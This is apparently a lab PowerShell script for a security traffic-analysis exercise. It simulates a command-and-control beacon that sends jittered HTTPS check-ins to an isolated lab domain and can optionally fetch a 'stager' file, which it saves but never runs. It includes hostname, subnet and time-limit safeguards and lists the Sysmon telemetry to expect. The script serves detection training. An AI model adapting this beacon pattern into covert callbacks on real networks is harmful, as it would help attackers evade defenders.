<#
.SYNOPSIS
    BASE-05 : Traffic analysis for security
    LAB-ONLY benign beacon simulator. Run on WS02 in Windows PowerShell 5.1 (powershell.exe).

.DESCRIPTION
    Produces the network pattern of a command-and-control beacon so you can capture and analyse it:
      1. optional stager: one HTTP GET for /update/kb-check.ps1, saved to %TEMP% as text and NOT executed
      2. a loop of HTTPS GETs to /api/v2/metrics every SleepSeconds +/- JitterPercent, one new TCP
         connection each time, TLS 1.2, with the default Windows PowerShell 5.1 User-Agent
    It receives a small JSON answer and throws it away. It never executes anything it downloads.
    It stops by itself after DurationMinutes.

    Telemetry you should see on WS02 (Sysmon from BASE-01, sysmon-modular config):
      Sysmon 1  powershell.exe with this script on the command line
      Sysmon 22 QueryName cdn-metrics-sync.test (when the DNS cache entry has expired)
      Sysmon 3  powershell.exe -> 10.10.99.5:443, Initiated true (if the config logs PowerShell network events)
      Sysmon 11 %TEMP%\kb-check.ps1 (with -Stager)
    And on the wire (Security Onion sensor): DNS to DC01, HTTP to 10.10.99.5:80, TLS 1.2 to 10.10.99.5:443.

    SAFETY
      - Lab only. Refuses to run if the domain does not resolve into the isolated attacker segment
        10.10.99.0/24, or if the computer name is not WS02 (override with -LabOk on another lab VM).
      - Certificate validation is relaxed ONLY for a certificate whose subject is exactly CN=<Domain>,
        and only inside this PowerShell process. The original callback is restored on exit.
      - Take a snapshot of WS02 before you start.

.PARAMETER Domain
    Lab domain created on DC01 by BASE-05-Setup-BeaconDns.ps1. Default cdn-metrics-sync.test.
.PARAMETER SleepSeconds
    Base interval. Default 60.
.PARAMETER JitterPercent
    Uniform jitter around the base interval, 0 to 50. Default 20 (so 48 to 72 seconds).
.PARAMETER DurationMinutes
    Stop after this many minutes. Default 120, maximum 480.
.PARAMETER Stager
    Do the one-time HTTP download first (as text, never executed).
.PARAMETER LabOk
    Allow a computer name other than WS02.

.EXAMPLE
    # On WS02, as the normal lab user (s.rahimi), not elevated:
    powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Lab\BASE-05-Start-LabBeacon.ps1 -Stager

.EXAMPLE
    # Shorter run for testing the capture
    powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Lab\BASE-05-Start-LabBeacon.ps1 -DurationMinutes 15

.NOTES
    Windows PowerShell 5.1 on Windows 11 24H2 is the target, because its User-Agent and its Schannel TLS
    stack are what the chapter analyses. PowerShell 7 works too but produces a different User-Agent
    (Mozilla/5.0 (...) PowerShell/7.x) and a different TLS ClientHello, so a different JA3/JA4.
    Invoke-WebRequest is called with -UseBasicParsing: after the Windows PowerShell 5.1 security update of
    December 2025 (KB 5074596) a call without it can stop and ask for confirmation.
    NOT EXECUTED BY THE AUTHOR: written and reviewed by hand (Dec 2026). Run it with -DurationMinutes 3 first.
#>
[CmdletBinding()]
param(
    [string]$Domain = 'cdn-metrics-sync.test',
    [ValidateRange(5, 3600)][int]$SleepSeconds = 60,
    [ValidateRange(0, 50)][int]$JitterPercent = 20,
    [ValidateRange(1, 480)][int]$DurationMinutes = 120,
    [switch]$Stager,
    [switch]$LabOk
)

$ErrorActionPreference = 'Stop'

if ($env:COMPUTERNAME -ne 'WS02' -and -not $LabOk) {
    throw "This lab simulation is meant for WS02. Use -LabOk only on your own lab VM."
}

# --- the domain must resolve into the isolated attacker segment --------------------------------------
$addr = (Resolve-DnsName -Name $Domain -Type A -ErrorAction Stop | Where-Object { $_.Type -eq 'A' } |
         Select-Object -First 1).IPAddress
if (-not $addr -or $addr -notmatch '^10\.10\.99\.\d{1,3}$') {
    throw "$Domain resolves to '$addr', not into 10.10.99.0/24. Run BASE-05-Setup-BeaconDns.ps1 on DC01 first."
}
Write-Host "[*] LAB beacon: $Domain -> $addr, sleep $SleepSeconds s, jitter $JitterPercent %, for $DurationMinutes min"

# --- TLS 1.2 and a narrow certificate exception --------------------------------------------------------
$oldProtocol = [Net.ServicePointManager]::SecurityProtocol
$oldCallback = [Net.ServicePointManager]::ServerCertificateValidationCallback
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$expected = "CN=$Domain"
[Net.ServicePointManager]::ServerCertificateValidationCallback = {
    param($s, $certificate, $chain, $sslPolicyErrors)
    if ($sslPolicyErrors -eq [Net.Security.SslPolicyErrors]::None) { return $true }
    return ($certificate.Subject -eq $expected)
}.GetNewClosure()

# A short, stable host tag in the URL, like many real beacons. Not secret, not unique outside the lab.
$sha = [Security.Cryptography.SHA256]::Create()
$tag = -join ($sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($env:COMPUTERNAME))[0..3] | ForEach-Object { $_.ToString('x2') })

$stagerFile = Join-Path $env:TEMP 'kb-check.ps1'
$deadline = (Get-Date).AddMinutes($DurationMinutes)
$rand = New-Object System.Random
$n = 0

try {
    if ($Stager) {
        Invoke-WebRequest -UseBasicParsing -Uri "http://$Domain/update/kb-check.ps1" -OutFile $stagerFile
        Write-Host "[+] stager text saved to $stagerFile (not executed)"
        Start-Sleep -Seconds 19
    }
    while ((Get-Date) -lt $deadline) {
        $n++
        try {
            # A new TCP connection for every check-in: -DisableKeepAlive sends "Connection: Close".
            $r = Invoke-WebRequest -UseBasicParsing -Uri "https://$Domain/api/v2/metrics?h=$tag" `
                                   -DisableKeepAlive -TimeoutSec 15
            Write-Host ("[{0}] #{1} {2} {3} bytes" -f (Get-Date).ToUniversalTime().ToString('HH:mm:ssZ'), $n,
                        $r.StatusCode, $r.RawContentLength)
        } catch {
            Write-Host ("[{0}] #{1} failed: {2}" -f (Get-Date).ToUniversalTime().ToString('HH:mm:ssZ'), $n,
                        $_.Exception.Message)
        }
        $factor = 1 + (($rand.NextDouble() * 2 - 1) * $JitterPercent / 100)
        Start-Sleep -Milliseconds ([int]($SleepSeconds * 1000 * $factor))
    }
}
finally {
    [Net.ServicePointManager]::ServerCertificateValidationCallback = $oldCallback
    [Net.ServicePointManager]::SecurityProtocol = $oldProtocol
    Write-Host "[*] LAB beacon stopped after $n check-ins. Stager file (if any): $stagerFile - delete it with:"
    Write-Host "    Remove-Item '$stagerFile' -ErrorAction SilentlyContinue"
}
